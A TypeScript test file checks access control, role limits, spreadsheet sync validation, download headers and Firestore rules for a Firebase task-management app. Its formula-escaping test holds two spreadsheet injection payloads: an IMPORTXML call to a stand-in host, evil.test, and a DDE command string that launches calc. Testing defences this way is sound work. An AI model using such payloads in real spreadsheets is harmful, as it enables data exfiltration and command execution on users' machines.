import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { TASK_STATUSES } from '../lib/firebase/validation';
import { EMPLOYEE_REGISTER_HEADERS } from '../lib/firebase/authAccountsHelpers';
import { escapeSheetCell, planEmployeeSheetSync, validateRegisterHeaders } from '../lib/google/sheetsHelpers';
import { canManageTargetRole } from '../server/companyAuthHelpers';
import { canActorAccessTaskRecord, resolveSafeDownloadHeaders } from '../server/driveStorageHelpers';

const ROOT = process.cwd();

test('employee cannot access another employee task or attachment across departments', () => {
  const allowed = canActorAccessTaskRecord({
    role: 'employee',
    employeeId: 'emp-a',
    departmentId: 'dept-sales',
    task: {
      creatorId: 'emp-b',
      assigneeId: 'emp-c',
      reviewerId: 'emp-d',
      departmentId: 'dept-accounts',
      additionalAssigneeIds: ['emp-e'],
    },
  });
  assert.equal(allowed, false);

  const sameDeptOtherTask = canActorAccessTaskRecord({
    role: 'employee',
    employeeId: 'emp-a',
    departmentId: 'dept-sales',
    task: {
      creatorId: 'emp-b',
      assigneeId: 'emp-c',
      reviewerId: null,
      departmentId: 'dept-sales',
    },
  });
  assert.equal(sameDeptOtherTask, false);

  const assignedTask = canActorAccessTaskRecord({
    role: 'employee',
    employeeId: 'emp-a',
    departmentId: 'dept-sales',
    task: {
      creatorId: 'emp-b',
      assigneeId: 'emp-a',
      departmentId: 'dept-accounts',
    },
  });
  assert.equal(assignedTask, true);
});

test('department manager cannot access unauthorised departments', () => {
  const otherDeptAllowed = canActorAccessTaskRecord({
    role: 'department_manager',
    employeeId: 'mgr-sales',
    departmentId: 'dept-sales',
    task: {
      creatorId: 'emp-hr',
      assigneeId: 'emp-hr-2',
      reviewerId: 'mgr-hr',
      departmentId: 'dept-hr',
    },
  });
  assert.equal(otherDeptAllowed, false);

  const ownDeptAllowed = canActorAccessTaskRecord({
    role: 'department_manager',
    employeeId: 'mgr-sales',
    departmentId: 'dept-sales',
    task: {
      creatorId: 'emp-s1',
      assigneeId: 'emp-s2',
      departmentId: 'dept-sales',
    },
  });
  assert.equal(ownDeptAllowed, true);
});

test('normal admin or director cannot perform super_admin account actions', () => {
  assert.equal(canManageTargetRole('director', 'super_admin').allowed, false);
  assert.equal(canManageTargetRole('director', 'director').allowed, false);
  assert.equal(canManageTargetRole('director', 'department_manager').allowed, true);
  assert.equal(canManageTargetRole('department_manager', 'employee').allowed, false);
  assert.equal(canManageTargetRole('employee', 'employee').allowed, false);
  assert.equal(canManageTargetRole('super_admin', 'super_admin').allowed, true);
  assert.equal(canManageTargetRole('super_admin', 'director').allowed, true);
});

test('unauthorised spreadsheet edits cannot change application permissions or inject formulas', () => {
  // Option A register has strictly 5 columns and zero password/role/permission columns
  assert.equal(EMPLOYEE_REGISTER_HEADERS.length, 5);
  for (const h of EMPLOYEE_REGISTER_HEADERS) {
    assert.equal(/password$|role|permission/i.test(h), false);
  }

  const tamperedHeaders = ['Employee ID', 'Employee Name', 'Role', 'Permissions', 'Last Updated'];
  assert.equal(validateRegisterHeaders(tamperedHeaders).valid, false);

  const plan = planEmployeeSheetSync(
    [tamperedHeaders, ['EMP1', 'Attacker', 'super_admin', 'ALL', '2027-01-01']],
    [{ employeeCode: 'EMP1', name: 'Normal User', loginId: 'EMP1', passwordStatus: 'temporary' }]
  );
  assert.equal(plan.headerValid, false);
  assert.equal(plan.updates.length, 0);
  assert.equal(plan.appends.length, 0);

  // Formula-injection strings are prefixed with apostrophe
  assert.equal(escapeSheetCell('=IMPORTXML("https://evil.test","//a")').startsWith("'="), true);
  assert.equal(escapeSheetCell('+cmd|"/C calc"!A0').startsWith("'+"), true);
});

test('proxy download headers force attachment and octet-stream for unsafe MIME types', () => {
  const htmlRes = resolveSafeDownloadHeaders('text/html', 'payload.html', false);
  assert.equal(htmlRes.contentType, 'application/octet-stream');
  assert.match(htmlRes.contentDisposition, /^attachment;/);

  const svgRes = resolveSafeDownloadHeaders('image/svg+xml', 'xss.svg', false);
  assert.equal(svgRes.contentType, 'application/octet-stream');
  assert.match(svgRes.contentDisposition, /^attachment;/);

  const pdfRes = resolveSafeDownloadHeaders('application/pdf', 'invoice.pdf', false);
  assert.equal(pdfRes.contentType, 'application/pdf');
  assert.match(pdfRes.contentDisposition, /^inline;/);

  const txtRes = resolveSafeDownloadHeaders('text/plain', 'notes.txt', false);
  assert.equal(txtRes.contentType, 'text/plain');
  assert.match(txtRes.contentDisposition, /^attachment;/);
});

test('firestore.rules, firebase-blueprint.json, validation.ts, and _headers enforce hardened invariants', () => {
  const rules = fs.readFileSync(path.join(ROOT, 'firestore.rules'), 'utf8');
  const blueprint = JSON.parse(fs.readFileSync(path.join(ROOT, 'firebase-blueprint.json'), 'utf8')) as {
    entities: { Task: { properties: { status: { enum: string[] } } } };
  };
  const headers = fs.readFileSync(path.join(ROOT, 'public', '_headers'), 'utf8');

  // Active check + Super Admin boundary present in rules
  assert.match(rules, /function isSuperAdmin\(\)/);
  assert.match(rules, /data\.active == true/);
  assert.match(rules, /match \/admins\/\{uid\}[\s\S]*?allow create: if isSuperAdmin\(\)/);
  assert.match(rules, /match \/permissionMatrix\/\{entryId\}[\s\S]*?allow update: if isSuperAdmin\(\)/);
  assert.match(rules, /match \/authIdentities\/\{loginIdNormalized\}[\s\S]*?allow get, list: if isSuperAdmin\(\)/);
  assert.match(rules, /match \/systemSettings\/\{settingId\}[\s\S]*?allow update: if isSuperAdmin\(\)/);

  // Exact 8 canonical statuses aligned across validation, blueprint, and rules
  assert.equal(TASK_STATUSES.length, 8);
  assert.deepEqual(blueprint.entities.Task.properties.status.enum, [...TASK_STATUSES]);
  for (const status of TASK_STATUSES) {
    assert.ok(rules.includes(`'${status}'`), `firestore.rules missing canonical status: ${status}`);
  }

  // Sole owner email preserved, old email absent
  assert.ok(rules.includes('hardikgautam.2002@gmail.com'));
  assert.equal(rules.includes('bpsr501@gmail.com'), false);

  // Baseline security headers present in public/_headers
  assert.match(headers, /X-Content-Type-Options:\s*nosniff/);
  assert.match(headers, /Referrer-Policy:\s*strict-origin-when-cross-origin/);
  assert.match(headers, /Permissions-Policy:/);
  assert.match(headers, /Strict-Transport-Security:/);
});
